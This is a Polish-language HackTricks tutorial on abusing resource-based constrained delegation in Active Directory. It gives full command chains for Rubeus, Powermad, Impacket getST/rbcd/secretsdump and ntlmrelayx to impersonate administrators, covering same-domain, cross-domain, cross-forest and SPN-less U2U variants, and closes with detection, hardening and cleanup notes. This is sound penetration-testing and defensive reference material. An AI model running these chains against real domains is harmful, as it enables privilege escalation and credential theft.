# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>Delegowanie ograniczone oparte na zasobie

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>Podstawy delegowania ograniczonego opartego na zasobie

Delegowanie ograniczone oparte na zasobie (RBCD) jest podobne do [delegowania ograniczonego](constrained-delegation.md), ale kierunek zaufania jest odwrotny. W tradycyjnym delegowaniu ograniczonym zapisywane są usługi, do których podmiot może delegować; w RBCD obiekt **zasobu docelowego** określa, które podmioty mogą podszywać się pod użytkowników wobec tego zasobu.<sup>[[12]](#references)</sup>

Atrybut _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ obiektu docelowego zawiera deskryptor zabezpieczeń wskazujący podmioty uprawnione do działania w imieniu innych tożsamości wobec tego zasobu.

Inną istotną różnicą jest to, że podmiot mający wystarczające **uprawnienia do zapisu na koncie komputera** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` i podobne uprawnienia) może móc ustawić atrybut _**msDS-AllowedToActOnBehalfOfOtherIdentity**_. Konfigurowanie tradycyjnego delegowania ograniczonego zwykle wymaga bardziej uprzywilejowanego dostępu administracyjnego.<sup>[[1]](#references)</sup>

Mówiąc dokładniej, zmiana ustawień klasycznego delegowania ograniczonego jest zwykle chroniona przez uprawnienie `SeEnableDelegationPrivilege` na kontrolerze domeny, które zazwyczaj przysługuje administratorom o wysokich uprawnieniach. W RBCD decyzja zależy od deskryptora zabezpieczeń obiektu docelowego, dlatego dostęp do zapisu właściwości odpowiedniego obiektu komputera może wystarczyć bez tego uprawnienia użytkownika.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>Nowe pojęcia

Flaga **`TrustedToAuthForDelegation`** w atrybucie `userAccountControl` jest często opisywana jako warunek wstępny dla **S4U2Self**, ale jest to niepełne stwierdzenie.\
Podmiot usługi z SPN może żądać S4U2Self bez tej flagi. Gdy ustawiono `TrustedToAuthForDelegation`, zwrócony bilet usługi jest **możliwy do przekazania**; bez tej flagi bilet zwykle **nie może być przekazany**.<sup>[[5]](#references)</sup>

Tradycyjne delegowanie ograniczone odrzuca **nieprzekazywalny TGS** na etapie S4U2Proxy. RBCD może zaakceptować ten bilet S4U2Self, jeśli deskryptor zabezpieczeń zasobu docelowego upoważnia żądającą usługę.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>Struktura ataku

> Jeśli masz **uprawnienia równoważne uprawnieniom zapisu** do **konta komputera**, możesz uzyskać uprzywilejowany dostęp do tego komputera.

Załóżmy, że atakujący ma już **uprawnienia równoważne uprawnieniom zapisu do obiektu komputera będącego celem**.

1. Atakujący **przejmuje** konto z **SPN** lub **tworzy takie konto** („Usługa A”). Domyślnie uwierzytelniony użytkownik domeny może utworzyć maksymalnie 10 obiektów komputerów, zgodnie z ustawieniem **_MachineAccountQuota_**; obiekt komputera automatycznie udostępnia użyteczne SPN-y.
2. Atakujący **nadużywa uprawnienia WRITE** do komputera będącego celem (Usługa B), aby skonfigurować **delegowanie ograniczone oparte na zasobie, zezwalające Usłudze A na podszywanie się pod dowolnego użytkownika** wobec tego komputera (Usługi B).
3. Atakujący używa Rubeusa do przeprowadzenia **pełnego ataku S4U** (S4U2Self i S4U2Proxy) z Usługi A do Usługi B dla użytkownika **mającego uprzywilejowany dostęp do Usługi B**.
   1. S4U2Self (z przejętego lub utworzonego konta SPN): zażądaj **biletu TGS reprezentującego administratora dla Usługi A** (nieprzekazywalnego).
   2. S4U2Proxy: użyj tego **nieprzekazywalnego biletu TGS** , aby zażądać biletu usługi reprezentującego **administratora** na **hoście będącym celem**.
   3. Nieprzekazywalny bilet może nadal działać w tym przepływie RBCD, ponieważ Usługa A jest upoważniona w deskryptorze zabezpieczeń zasobu docelowego.
4. Napastnik może wykonać atak **pass-the-ticket** i **podszyć się** pod użytkownika, aby uzyskać **dostęp do zaatakowanej usługi ServiceB**.<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` zamyka domyślną ścieżkę tworzenia komputerów, ale nie odbiera uprawnień do zapisu obiektu docelowego komputera ani kontroli nad istniejącym kontem. Kontrolowany zwykły użytkownik bez SPN może czasami posłużyć jako podmiot delegujący za pośrednictwem [metody U2U bez SPN](#spn-less-cross-domain--cross-forest-rbcd), także w obrębie jednej domeny. Ta ścieżka nadal wymaga skutecznego prawa zapisu RBCD, kontroli nad poświadczeniami delegującego użytkownika, tożsamości, pod którą można się podszyć, zgodnego z Kerberosem sposobu szyfrowania oraz zmiany skrótu NT zakłócającej działanie konta. Traktuj je jako odrębne warunki wstępne; pusty atrybut RBCD ani zerowy limit nie dowodzą same w sobie ani powodzenia, ani bezpieczeństwa.

Istniejący deskryptor RBCD może również wskazywać **grupę** , a nie bezpośrednio delegujący komputer. Jeśli kontrolujesz konto komputera z przypisanym SPN i możesz dodać je do tej grupy, nowe członkostwo może zapewnić ścieżkę delegowania bez zmiany atrybutu RBCD komputera docelowego. Zanim uznasz, że ta ścieżka działa, sprawdź efektywną listę ACL grupy dotyczącą zapisu członkostwa (w tym wpisy ACE typu deny), członkostwo zagnieżdżone i odświeżanie tokenów, identyfikator SID podmiotu zabezpieczeń deskryptora, ograniczenia delegowania konta, pod które się podszywasz, oraz SPN usługi docelowej.

Aby sprawdzić _**MachineAccountQuota**_ domeny, możesz użyć:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>Atak

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>Tworzenie obiektu komputera

Możesz utworzyć obiekt komputera w domenie za pomocą **[powermad](https://github.com/Kevin-Robertson/Powermad):**<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>Konfigurowanie delegowania ograniczonego na podstawie zasobów

**Za pomocą modułu PowerShell Active Directory**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**Za pomocą powerview**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>Przeprowadzenie pełnego ataku S4U (Windows/Rubeus)

Najpierw utworzyliśmy nowy obiekt komputera z hasłem `123456`, więc potrzebujemy skrótu tego hasła:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

Spowoduje to wyświetlenie skrótów RC4 i AES dla tego konta.\
Teraz można przeprowadzić atak:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Możesz wygenerować dodatkowe bilety dla kolejnych usług, prosząc o nie tylko raz, za pomocą parametru `/altservice` w Rubeus:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Użytkownicy mogą mieć zaznaczoną opcję **„Konto jest poufne i nie można go delegować”** . Jeśli ta flaga jest włączona, nie można się podszyć pod to konto w ramach tego przepływu delegowania. BloodHound udostępnia tę właściwość podczas analizy.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Narzędzia dla Linuksa: kompleksowa obsługa RBCD za pomocą Impacket (2024+)

Jeśli pracujesz w systemie Linux, możesz przeprowadzić pełny łańcuch RBCD, używając oficjalnych narzędzi Impacket:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

Uwagi
- Jeśli wymuszane jest podpisywanie LDAP/LDAPS, użyj `impacket-rbcd -use-ldaps ...`.
- Preferuj klucze AES; wiele nowoczesnych domen ogranicza RC4. Impacket i Rubeus obsługują wyłącznie przepływy AES.
- Impacket może przepisać `sname` („AnySPN”) na potrzeby niektórych narzędzi, ale w miarę możliwości uzyskaj poprawny SPN (np. CIFS/LDAP/HTTP/HOST/MSSQLSvc).

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>Odbijające RBCD dla delegatora Kerberos-only bez SPN

Przejęty użytkownik z **`msDS-AllowedToDelegateTo`, ale bez SPN ani `TrustedToAuthForDelegation`** nie może uzyskać przekazywalnego biletu dowodowego potrzebnego do [delegowanie ograniczone wyłącznie do Kerberosa](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) przy użyciu zwykłego S4U2Self.<sup>[[1]](#references)[[18]](#references)</sup> Jeśli ten użytkownik może zapisywać RBCD we **własnym** obiekcie AD, konto z SPN kontrolowane przez atakującego może najpierw delegować *do użytkownika* .<sup>[[1]](#references)[[18]](#references)</sup> Ten etap RBCD daje przekazywalny bilet dla podszywającego się użytkownika do konta bez SPN, który staje się dowodem dla drugiego S4U2Proxy do SPN znajdującego się na liście dozwolonej delegacji klasycznej przejętego konta.<sup>[[18]](#references)[[19]](#references)</sup>

W pierwszym etapie, bez SPN, żądanie S4U2Proxy konta pomocniczego musi używać **U2U**: `enc-tkt-in-skey` powoduje, że KDC szyfruje bilet kluczem sesyjnym TGT delegatora, zamiast wyszukiwać klucz SPN.<sup>[[18]](#references)[[19]](#references)</sup> KDC potrzebuje również bitu RBCD w `PA-PAC-OPTIONS`, TGT delegatora i biletu dowodowego S4U2Self.<sup>[[18]](#references)[[20]](#references)</sup> Fork `getST.py` autora dla Impacket dodaje opcje `-nospn` i `-tgt` dla tego żądania; obsługa `-nospn`/`-tgt` znajduje się w PR #2324 do upstreamowego Impacket, dlatego użyj podlinkowanego forka, zamiast zakładać, że standardowy `getST.py` obsługuje ten etap.<sup>[[18]](#references)[[20]](#references)</sup>

W tym przykładzie zakłada się, że konto `svc_web` zostało przejęte, może modyfikować własny atrybut RBCD i ma uprawnienia do delegowania do `host/dc01.corp.local`. Zakłada się również, że można utworzyć konto pomocnicze ze SPN, RC4 jest dozwolone, a wybrany użytkownik `Administrator` może być delegowany. Zażądaj **TGT RC4** , używając skrótu NT przejętego konta. Uruchom **pierwszy** `getST.py` z forka autora; sprawdź wynik `describeTicket.py` i wstaw poniżej **klucz sesyjny TGT RC4** . Ostatni `getST.py` może pochodzić ze standardowego Impacket. Zażądaj TGT **przed** zmianą skrótu NT; ta zmiana zakłóci działanie konta usługi do czasu zresetowania jego hasła.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

W przeciwieństwie do opisanej [poniżej ścieżki RBCD bez SPN](#spn-less-cross-domain--cross-forest-rbcd), w tym łańcuchu konto bez SPN jest **celem RBCD, a następnie delegatorem klasycznego KCD**. Nadal potrzebne jest inne kontrolowane konto ze SPN. Jeśli `MachineAccountQuota=0`, nowy komputer może zastąpić już kontrolowane konto SPN; sam zerowy limit nie uniemożliwia tej ścieżki.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>RBCD między domenami i lasami

Jeśli kontrolowany przez ciebie **podmiot delegujący** znajduje się w **innej domenie** (lub nawet w **innym lesie**) niż **komputer zasobu**, nadużycie nadal dotyczy **RBCD**, ale przepływ biletów nie przebiega już jak typowy, jedn domenowy `S4U2Self -> S4U2Proxy`.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>RBCD między domenami: skonfiguruj obcy podmiot za pomocą SID

Gdy ustawiasz `msDS-AllowedToActOnBehalfOfOtherIdentity` z poziomu **innej domeny**, maszyna lub użytkownik z obcej domeny mogą **nie być możliwi do wyszukania po nazwie** w LDAP domeny docelowej. W takim przypadku skonfiguruj wpis delegowania, używając **SID** obcego podmiotu zamiast jego sAMAccountName/UPN.

Jest to szczególnie istotne przy przekazywaniu NTLM do LDAP za pomocą `ntlmrelayx.py`:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` informuje `ntlmrelayx.py`, że `--escalate-user` należy traktować jako SID, co jest wymagane, gdy konto delegujące pochodzi z innej domeny niż domena docelowa.
- Nawet jeśli narzędzie wyświetli komunikat `User not found in LDAP`, zapis delegacji może się powieść, ponieważ deskryptor zabezpieczeń przechowuje bezpośrednio obcy SID.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>RBCD między domenami: sekwencja S4U między obszarami Kerberos

Gdy obcy podmiot znajdzie się w `msDS-AllowedToActOnBehalfOfOtherIdentity`, działający przepływ między domenami wygląda następująco:<sup>[[9]](#references)[[13]](#references)</sup>

1. Uzyskaj **TGT** dla podmiotu delegującego z jego własnej domeny.
2. Zażądaj **referencyjnego TGT** dla `krbtgt/<target-domain>`.
3. Zażądaj **referencyjnego biletu S4U2Self między obszarami Kerberos** dla podszywanego użytkownika na kontrolerze domeny docelowej.
4. Zażądaj właściwego biletu **S4U2Self** dla tego użytkownika z powrotem w domenie delegującej.
5. Wykonaj **S4U2Proxy** w domenie delegującej, aby uzyskać bilet referencyjny do domeny docelowej.
6. Wykonaj końcowe **S4U2Proxy** na kontrolerze domeny docelowej, aby uzyskać bilet usługi dla `cifs/host.target`, `host/host.target` itd.

Dlatego standardowe narzędzia Linuksa często zawodzą w przypadku RBCD między domenami:<sup>[[9]](#references)</sup>
- **realm** żądania może wymagać innej wartości niż obszar Kerberos TGT używanego w `TGS-REQ`
- łańcuch wymaga **niezależnych etapów S4U2Proxy**, a nie tylko `S4U2Self` lub `S4U2Self` bezpośrednio po którym następuje pojedyncze `S4U2Proxy`

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>RBCD między domenami z Linuksa

Synacktiv opublikował implementację `getST.py` w Impacket, która odtwarza sekwencję między obszarami Kerberos z poziomu Linuksa, jawnie obsługując oba kontrolery KDC:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

W praktyce nowe argumenty to:
- `-dc-ip`: kontroler domeny **delegującej**
- `-targetdomain`: domena **komputera będącego zasobem**
- `-targetdc`: kontroler domeny **domeny zasobu**

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>Ograniczenia RBCD między lasami

RBCD między lasami ma istotne ograniczenie: **podszywany użytkownik musi należeć do tego samego lasu co podmiot delegujący**. Innymi słowy, jeśli kontrolowane przez Ciebie konto komputera znajduje się w `valhalla.local`, a zasób docelowy w `asgard.local`, zazwyczaj **nie możesz** podszywać się pod dowolnych użytkowników z `asgard.local` w celu uzyskania dostępu do tego zasobu za pośrednictwem RBCD.<sup>[[9]](#references)</sup>

Nadal można to wykorzystać, gdy:
- użytkownik z **lasu delegującego** jest **lokalnym administratorem** (lub ma inne uprawnienia) na hoście zasobu w drugim lesie
- zaufanie umożliwia wymagany przebieg uwierzytelniania, a obcy SID jest akceptowany w deskryptorze zabezpieczeń komputera docelowego

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>Osobliwości protokołu RBCD między lasami

RBCD między lasami to nie tylko „inna domena i zaufanie”. Zaobserwowany przebieg obejmuje dwie osobliwości, które często pomijają tradycyjne narzędzia:<sup>[[9]](#references)</sup>

1. Dodatkowe żądanie **S4U2Proxy** z ustawieniem **`PA-PAC-OPTIONS=branch-aware`**
2. Końcowy bilet usługi, który może zostać zwrócony z użyciem **RC4** , nawet jeśli zażądano innych typów szyfrowania

Praktyczny przebieg wygląda następująco:

1. Uzyskaj TGT dla podmiotu delegującego w lesie A.
2. Zażądaj **S4U2Self** dla podszywanego użytkownika w lesie A.
3. Zażądaj **S4U2Proxy** w lesie A, aby uzyskać referencyjny TGT dla lasu B.
4. Wyślij drugie żądanie **S4U2Proxy** w lesie A **bez** biletu S4U2Self jako biletu dodatkowego, ale z włączoną opcją `branch-aware`, aby uzyskać kolejny referencyjny TGT dla lasu B.
5. Opcjonalnie zażądaj zwykłego biletu usługi w lesie B dla podmiotu delegującego (ten bilet nie jest wymagany do końcowego nadużycia).
6. Użyj biletów referencyjnych z kroków 3 i 4, aby zażądać w lesie B końcowego biletu **S4U2Proxy** dla podszywanego użytkownika z lasu A do docelowego SPN.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>RBCD między lasami z systemu Linux

Ta sama gałąź Synacktiv Impacket dodaje przełącznik `-forest` dla tej logiki:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>Rekurencyjne RBCD w wielu domenach (3 lub więcej domen)

W **lasach wielodomenowych** zarówno **S4U2Self** , jak i **S4U2Proxy** mogą działać **rekurencyjnie** , zamiast kończyć działanie po jednym przekierowaniu:

- **Rekurencyjne S4U2Self**: pierwsze żądanie `S4U2Self` jest wysyłane do **domeny podszywanego użytkownika**, pośrednie przejścia między domeną nadrzędną i podrzędną odbywają się przy użyciu zwykłych przekierowań `TGS-REQ` dla `krbtgt/<REALM>`, a **końcowe `S4U2Self`** jest wysyłane w **własnej domenie podmiotu delegującego**.
- Oznacza to, że **sam fakt posiadania TGT** dla konta komputera może wystarczyć, by podszyć się pod **administratora z innej domeny w tym samym lesie** i zażądać `cifs/host`, `host/host`, `wsman/host` itd.
- **Rekurencyjne S4U2Proxy** podąża tą samą ścieżką zaufania: pośrednie przeskoki ponownie wykorzystują poprzedni bilet jako TGT podczas żądania kolejnego przekierowania `krbtgt/<REALM>`, a dopiero ostatni przeskok zwraca końcowy bilet usługi.<sup>[[10]](#references)</sup>

Praktyczny przykład w obrębie tego samego lasu:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>RBCD między domenami lub lasami bez SPN

Jeśli **podmiot delegujący jest użytkownikiem bez SPN**, ostatnie rekurencyjne żądanie `S4U2Self` kończy się błędem **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**. Obejściem jest **ponowienie wyłącznie ostatniego przeskoku jako `S4U2Self+U2U`**.<sup>[[10]](#references)</sup>

Krótki opis łańcucha nadużycia:

1. Uwierzytelnij się za pomocą **skrótu NT** , aby skłonić KDC do użycia **RC4-HMAC (etype 23)**.
2. Najpierw zażądaj **`-self -u2u`** i zachowaj ten bilet oddzielnie od późniejszego etapu proxy.
3. Wyodrębnij **klucz sesji TGT** za pomocą `describeTicket.py`.
4. Zastąp **skrót NT** użytkownika tym **kluczem sesji** , używając `changepasswd.py -newhashes <session_key>`.
5. Użyj ponownie biletu `S4U2Self+U2U` jako **`-additional-ticket`** podczas osobnego żądania **`-proxy`** .

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Ograniczenia operacyjne:

- Gdy **pierwszy zaufany przeskok prowadzi już do innego lasu**, wybierz **algorytm uwzględniający gałęzie** (`getST.py ... -forest`), aby dopasować działanie do natywnego zachowania systemu Windows. Jeśli obcy las pojawia się w łańcuchu dopiero **później** , rekurencyjny przepływ nieuwzględniający gałęzi może nadal działać.<sup>[[9]](#references)</sup>
- Na kontrolerach domeny **Windows Server 2022/2025** wymuszenie RC4 może kończyć się błędem **`KDC_ERR_ETYPE_NOSUPP`** z powodu wycofywania RC4; może to uniemożliwić **RBCD bez SPN** , mimo że klasyczne RBCD oparte na SPN nadal działa z AES.<sup>[[15]](#references)</sup>
- Uruchom **`S4U2Self+U2U` przed zmianą skrótu/hasła użytkownika**: `SamrChangePasswordUser` **nie** przelicza kluczy AES Kerberos konta, więc wcześniejsza zmiana hasła może zakłócić późniejsze żądania biletów.<sup>[[14]](#references)</sup>
- Konto, którego tożsamość jest podszywana, nadal musi **zezwalać na delegowanie**: **Użytkownicy chronieni** oraz konta z ustawieniem **`NOT_DELEGATED`** / **„Konto jest wrażliwe i nie można go delegować”** blokują ten łańcuch.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>Uwagi dotyczące wykrywania i zabezpieczeń

- Ścieżki RBCD między domenami/lasami są nadal zwykle tworzone przez **nadużycie list ACL** lub **przekazanie do LDAP**. Włącz na kontrolerach domeny **podpisywanie LDAP** i **powiązanie kanału LDAP** , aby zablokować typowe ścieżki konfiguracji.
- Przeprowadź audyt uprawnień do zapisu atrybutu `msDS-AllowedToActOnBehalfOfOtherIdentity` obiektów komputerów i rozwiąż zapisane identyfikatory SID, w tym **obce podmioty zabezpieczeń**.
- W środowiskach z wieloma relacjami zaufania sprawdź **uwierzytelnianie selektywne**, **filtrowanie SID** oraz to, czy użytkownicy z obcego lasu mają uprawnienia **lokalnego administratora** na hostach zasobów.

### <span class="translation-source-anchor" id="accessing"></span>Uzyskiwanie dostępu

Ostatni wiersz polecenia wykona **pełny atak S4U i wstrzyknie bilet TGS** z konta Administrator na hoście ofiary do **pamięci**.\
W tym przykładzie zażądano biletu TGS dla usługi **CIFS** z konta Administrator, więc będzie można uzyskać dostęp do **C$**:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>Nadużywanie różnych biletów usługowych

Więcej informacji o [**dostępnych biletach usługowych znajdziesz tutaj**](silver-ticket.md#available-services).

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>Wyliczanie, audyt i czyszczenie

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>Wylicz komputery ze skonfigurowanym RBCD

PowerShell (dekodowanie SD w celu rozwiązania identyfikatorów SID):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (odczyt lub opróżnienie jednym poleceniem):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>Czyszczenie / resetowanie RBCD

- PowerShell (wyczyść atrybut):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Błędy Kerberos

- **`KDC_ERR_ETYPE_NOTSUPP`**: oznacza to, że Kerberos skonfigurowano tak, by nie używał DES ani RC4, a podajesz tylko skrót RC4. Podaj Rubeusowi co najmniej skrót AES256 (albo po prostu podaj mu skróty RC4, AES128 i AES256). Przykład: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** podczas `-self` dla zwykłego użytkownika: delegujący podmiot prawdopodobnie **nie ma SPN**. Ponów **ostatni etap** jako **`S4U2Self+U2U`** , zamiast zwykłego `S4U2Self`.<sup>[[10]](#references)</sup>
- **`KDC_ERR_ETYPE_NOSUPP`** podczas **RBCD bez SPN**: nowsze kontrolery domeny mogą odrzucać wymuszaną ścieżkę **RC4-HMAC** wymaganą przez sztuczkę `S4U2Self+U2U` + podstawianie klucza sesji. Zamiast tego spróbuj klasycznej ścieżki RBCD **opartej na SPN** z AES.<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: oznacza to, że czas na bieżącym komputerze różni się od czasu kontrolera domeny, przez co Kerberos nie działa prawidłowo.
- **`preauth_failed`**: oznacza to, że podana nazwa użytkownika i skróty nie umożliwiają zalogowania. Podczas generowania skrótów mogło zabraknąć znaku „$” w nazwie użytkownika (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
